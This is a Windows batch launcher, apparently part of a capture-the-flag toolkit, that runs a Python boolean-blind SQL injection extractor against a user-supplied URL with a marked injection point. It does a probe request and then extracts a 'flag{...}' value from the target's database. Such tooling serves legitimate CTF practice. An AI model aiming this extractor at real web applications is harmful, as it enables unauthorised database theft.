@echo off
setlocal

rem Keep python output UTF-8 even when it is redirected or piped,
rem otherwise Chinese text turns into mojibake or raises UnicodeEncodeError.
set "PYTHONIOENCODING=utf-8"
set "PYTHONUTF8=1"
cd /d "%~dp0"

echo ============================================================
echo   STEP 2 - EXTRACT THE FLAG
echo ============================================================
echo.
echo Best flow: run 1_diag.bat first. It writes last_result.json,
echo and this step then uses exactly the payload shape that works
echo for your target.
echo.

where python >nul 2>&1
if errorlevel 1 goto nopython
if not exist "bool_blind.py" goto nofiles
if not exist "run_extract.py" goto nofiles

set "TARGET_URL=%~1"
if not "%TARGET_URL%"=="" goto haveinput

echo Paste the target URL, or just press Enter to reuse the URL from
echo the last diagnosis run. Put * where the injection goes.
echo   example: http://site/login?username=*^&password=111
echo.
set /p TARGET_URL="URL: "

:haveinput
rem chcp must come after set /p, otherwise set /p reads empty on redirected stdin.
chcp 65001 >nul 2>&1

echo.
echo ------------------------------------------------------------
echo [1/2] Self check - 6 requests. Wait for: self check passed
echo ------------------------------------------------------------
python run_extract.py --probe --url "%TARGET_URL%" --what database

echo.
echo ------------------------------------------------------------
echo [2/2] Extracting the flag. A few seconds to a minute.
echo ------------------------------------------------------------
python run_extract.py --url "%TARGET_URL%" --what flag --threads 2 --delay 0.1

echo.
echo ============================================================
echo Look for the line:   FLAG: flag{...}
echo.
echo Lots of \x7f, or self check unstable -
echo   rerun 1_diag.bat, this shape does not fit your target.
echo Flag table does not exist -
echo   run 3_tables.bat
echo ============================================================
pause
exit /b 0

:nopython
echo [x] python not found. Install Python 3.6 or newer, tick Add to PATH.
echo.
pause
exit /b 1

:nofiles
echo [x] Some files are missing. Keep all files of this folder together.
echo     Current folder: %cd%
echo.
pause
exit /b 1
